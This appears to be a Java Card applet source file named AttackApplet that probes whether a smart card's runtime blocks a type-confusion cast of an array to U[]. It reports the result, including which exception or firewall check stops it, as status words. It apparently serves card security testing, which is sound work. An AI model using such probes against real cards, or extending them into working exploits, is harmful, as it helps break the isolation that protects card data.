package rtkattack;

import javacard.framework.APDU;
import javacard.framework.Applet;
import javacard.framework.ISOException;
import javacard.framework.Util;
import rtklib.ArrayFactory;

public final class AttackApplet extends Applet {
  private AttackApplet() {
    register();
  }

  public static void install(byte[] buffer, short offset, byte length) {
    new AttackApplet();
  }

  private short probe() {
    short stage = 1;
    try {
      Object raw = ArrayFactory.create();
      if (raw == null) {
        return (short) 0x6E01;
      }
      stage = 2;
      U[] typed = (U[]) raw;
      stage = 3;
      U stored = new U();
      stage = 4;
      typed[0] = stored;
      stage = 5;
      U loaded = typed[0];
      if (loaded != stored) {
        return (short) 0x6E02;
      }
      stage = 6;
      return loaded instanceof U ? (short) 0xC303 : (short) 0x6E03;
    } catch (ClassCastException rejected) {
      return (short) (0x4C00 + stage);
    } catch (ArrayStoreException rejected) {
      return (short) (0xA500 + stage);
    } catch (SecurityException firewallOrFailure) {
      return (short) (0x5E00 + stage);
    }
  }

  public void process(APDU apdu) {
    byte[] buffer = apdu.getBuffer();
    if (buffer[0] == 0 && buffer[1] == (byte) 0xA4) {
      return;
    }
    if (buffer[1] != 0x30) {
      ISOException.throwIt((short) 0x6D00);
    }
    short result = probe();
    Util.setShort(buffer, (short) 0, result);
    apdu.setOutgoingAndSend((short) 0, (short) 2);
  }
}
